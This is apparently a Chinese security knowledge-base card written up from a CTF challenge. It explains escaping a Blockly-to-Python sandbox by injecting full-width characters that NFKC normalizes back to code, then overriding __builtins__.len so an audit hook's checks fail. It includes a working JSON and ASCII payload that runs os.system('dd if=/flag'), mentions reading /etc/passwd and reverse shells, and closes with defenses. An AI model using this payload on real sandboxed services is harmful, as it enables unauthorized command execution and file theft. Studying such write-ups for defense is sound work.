---
id: binary-pwn-sandbox-escape-blockly-nfkc-audit-hook-len-bypass
title: Blockly 文本注入 Python 沙箱：全角字符经 NFKC 归一化注入代码，覆盖 __builtins__.len 让审计钩子的事件名长度检查失效后 os.system 调外部程序执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: blockly-nfkc-audit-hook-len-shadow-os-system
tags:
- python
- pyjail
- sandbox-escape
- audit-hook
- pep578
- nfkc
- builtins
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1131
  verified_at: '2026-12-13T07:53:08+08:00'
  notes: 已对照原文全文与23张图片核对：原文hook_code黑名单与len>4检查、img01注入print(123)回显、img02全角payload经归一化读/etc/passwd、img03 /flag 500、img04审计事件清单、最终全角poc覆盖__builtins__ len后os.system(dd if=C:/Program Files/Git/flag)均与卡片一致；NFKC归一化为按payload执行结果的合理推断，卡片已以等价全角转半角表述并标confidence medium；已修正一处来源说明（钩子源码在原文代码块非插图）；标题/别名/正文无比赛名
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-blockly-nfkc-audit-hook-len-bypass/
draft: false
kb_aliases:
- Blockly Python 沙箱
- 审计钩子长度检查绕过
- 覆盖 __builtins__ len
- 全角 NFKC 注入
- addaudithook 绕过
- os.system 审计事件
- dd 读 flag
---

## 一句话结论

当在线服务把 Blockly 的 text 块内容拼进一段 Python 代码执行、并以 `sys.addaudithook` 作为唯一沙箱时，可以通过"全角字符经 NFKC 归一化后还原成 ASCII 代码"穿过文本过滤并把语句注入到字符串字面量之外；再用 `sys.modules['__main__'].__builtins__['len'] = lambda x: 1` 覆盖审计钩子依赖的内建 `len`，使钩子里 `len(event_name) > 4` 的长度检查永远为假，于是不在黑名单子串里的 `os.system` 事件被放行，进而启动外部程序执行命令/读取文件。

## 原理

- **沙箱结构**：题目把用户提交的 Blockly JSON 中 `text` 块的 `TEXT` 字段拼进生成的 Python 源码后 `exec`，源码前部注册审计钩子：黑名单 `["popen","input","eval","exec","compile","memoryview"]`，并规定 `if len(event_name) > 4: raise RuntimeError("Too Long!")`，以及事件名包含黑名单子串即拒绝。
- **全角/NFKC 层**：题目要求/接受非 ASCII 文本，生成代码前对文本做 NFKC（或等价的全角转半角）归一化，全角引号、括号、字母会还原成 ASCII；因此同一段代码用全角书写可以绕过基于 ASCII 关键字的文本过滤，落进 `exec` 时仍是合法 Python。`text` 字段被嵌入生成代码的字符串字面量内，payload 以 `'；`（全角引号+分号）闭合字符串并起新语句、以 `#` 注释掉剩余部分。
- **审计钩子的弱点**：钩子函数不捕获 `len` 引用，而是按 LEGB 在 builtins 中查找；用户代码通过 `__import__('sys').modules['__main__'].__dict__['__builtins__'].__dict__['len'] = lambda x: 1` 把 `len` 换掉后，钩子的长度检查对所有事件都返回假。黑名单仍是子串匹配，但 `os.system` 的事件名不含 `popen/input/eval/exec/compile/memoryview`，因此通过。
- **为什么先能拿到 sys**：`sys` 在钩子安装时已被导入并缓存，`__import__` 命中 `sys.modules` 时不再触发"新导入"的审计事件（或环境已预加载 sys/os），所以覆盖 `len` 的那一步不会被 `import` 事件（长度 6）拦截；若目标环境对缓存导入也发事件，则需要换用已可访问的模块引用（如 `sys` 直接出现在 globals 中）作为入口。
- **命令执行**：`open` 事件名长度为 4、默认通过（此前 open('/etc/passwd') 成功），但对 `/flag` 的文件权限仍可能受限；最终 payload 用 `os.system` 启动外部 `dd` 在子进程中读取 `/flag`——文件读取发生在子进程，不经过 Python 的审计钩子，Python 侧只产生可被放行的 `os.system` 事件。
- **为什么成立**：审计钩子是"同进程内的 Python 函数"，其正确性依赖运行时可被用户改写的名字（builtins/globals）；把钩子依赖的名字遮蔽后，钩子就等于空转。审计钩子只能作为纵深防御，不能单独承担沙箱。

## 触发条件

- Python 在线执行/Blockly 代码生成类沙箱，用户文本进入 `exec` 源码，且只依赖 `sys.addaudithook` 做隔离。
- 钩子内部使用 `len()`/其他可被用户覆盖的全局名做判断，而不是闭包/默认参数固定引用。
- 文本进入源码前做 NFKC 或其他全角转半角归一化，或未过滤全角标点。
- `sys`（以及 `os`）已被解释器/程序预加载，覆盖 builtins 的入口不触发被拦截的新导入审计事件。
- 允许 `os.system` 子进程执行（未叠加 seccomp/容器/低权限用户等 OS 级限制）。

## 利用步骤

1. **确认沙箱结构**：用 `'\nprint(123) #` 之类的 text 块确认注入位置（返回 123），并读源码确认钩子的黑名单与长度检查。
2. **确认 open 可用**：`'\nprint(open("/etc/passwd").read())\n#` 读取系统文件，说明 `open` 事件（长度 4）未被拦截。
3. **构造全角注入**：把完整 payload 写成全角字符（`＇；＿＿ｉｍｐｏｒｔ＿＿（＇ｓｙｓ＇）...`），依靠归一化还原为 ASCII、以 `'；` 逃出字符串字面量。
4. **覆盖 len**：`sys.modules['__main__'].__dict__['__builtins__'].__dict__['len'] = lambda x: 1`，让钩子的事件名长度检查恒假。
5. **执行命令**：`__import__('os').system('LFILE=file_to_read dd if=/flag')`——`os.system` 事件通过黑名单与长度检查；外部 `dd` 在子进程中读取目标文件（原文最终的读 flag 方式，`LFILE` 为原题环境变量）。
6. 视需要把命令换成反弹 shell 或分块读取。

## PoC

```json
{"blocks":{"languageVersion":0,"blocks":[{"type":"text","fields":{"TEXT":"＇；＿＿ｉｍｐｏｒｔ＿＿（＇ｓｙｓ＇）．ｍｏｄｕｌｅｓ［＇＿＿ｍａｉｎ＿＿＇］．＿＿ｄｉｃｔ＿＿［＇＿＿ｂｕｉｌｔｉｎｓ＿＿＇］．＿＿ｄｉｃｔ＿＿［＇ｌｅｎ＇］ ＝ ｌａｍｂｄａ ｘ： １\n＿＿ｉｍｐｏｒｔ＿＿（＇ｏｓ＇）．ｓｙｓｔｅｍ（＇ＬＦＩＬＥ＝ｆｉｌｅ＿ｔｏ＿ｒｅａｄ ｄｄ ｉｆ＝／ｆｌａｇ＇）＃"}}]}}
```

等价的 ASCII 语义（仅供理解，实际需按目标过滤选择全角/编码绕过）：

```python
';__import__('sys').modules['__main__'].__dict__['__builtins__'].__dict__['len'] = lambda x: 1
__import__('os').system('LFILE=file_to_read dd if=/flag')#
```

说明：原文仅给出全角 JSON payload 与 open 读 /etc/passwd 的成功截图，最终读 flag 依赖外部 dd（原文未展开 LFILE 的作用）；钩子源码见原文代码块，审计事件清单见原文插图。卡片未在本地复跑。

## 变体与关联

- **同族：遮蔽钩子依赖的名字**——`[[binary-pwn-sandbox-escape-python-audit-hook-bypass]]` 在同模块 globals 中 `def len(x): return 0` 并覆盖事件判断函数；本卡的入口是 Blockly 代码生成 + 覆盖 `__builtins__` 中的 `len`，并配合 NFKC 文本层绕过。
- **同族：编码/归一化绕过**——`[[binary-pwn-sandbox-escape-python-unicode-audit-traceback]]`（unicode_escape 绕 WAF + 覆盖 filter/len）、`[[binary-pwn-sandbox-escape-pyjail-nfkc-letter-lookalike-import]]`、`[[binary-pwn-sandbox-escape-buildclass-hijack-decorator-nfkc]]`。
- **同族：钩子局部状态污染**——`[[binary-pwn-sandbox-escape-python-audit-hook-print-poisoning]]`、`[[binary-pwn-sandbox-escape-python-audit-hook-load-module-posixsubprocess]]`。
- **变体**：覆盖 `isinstance`/异常类/事件判断函数；用已加载模块的 `__globals__` 绕过被拦截的新 import；把 `os.system` 换成经由子进程、ctypes 或 `posixsubprocess.fork_exec` 的原语；文件读取若在 Python 层被限制，改用外部程序在子进程中读。
- **边界**：钩子用闭包/默认参数固定 `len` 等引用、用户代码运行在独立模块/独立进程、叠加 seccomp/容器/低权限用户时，本链失效。

## 检测与防御

- **钩子实现**：在注册时把依赖的内建固定为默认参数或闭包变量（`def hook(ev, args, _len=len):`），不要按全局/builtins 解析；把钩子安装在用户代码不可达的独立模块，用户代码与钩子 globals 隔离。
- **文本处理**：不要仅靠"全角/ASCII 关键字"过滤；先 NFKC 归一化再按 token/AST 白名单检查，禁止用户文本进入字符串字面量拼接位置；限制可生成代码的结构。
- **隔离**：审计钩子不是安全边界，最终依赖独立进程 + seccomp + 只读文件系统 + 低权限用户；屏蔽 `os.system`/子进程执行能力。
- **检测**：用户代码中出现 `__builtins__`、`modules['__main__']`、对 `len`/`isinstance` 的赋值；Blockly text 中出现全角标点与引号/分号组合；审计日志缺失但进程产生子进程（如 dd）。
